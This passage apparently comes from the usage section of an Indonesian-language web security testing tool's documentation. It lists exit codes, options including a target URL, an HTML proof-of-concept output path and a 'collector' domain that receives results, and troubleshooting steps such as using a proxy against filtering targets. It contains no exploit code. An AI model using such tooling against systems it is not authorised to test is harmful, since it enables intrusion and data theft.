- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--url URL` | — |
| `--poc POC` | tulis PoC HTML ke path ini |
| `--collector COLLECTOR` | domain buat terima hasil |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
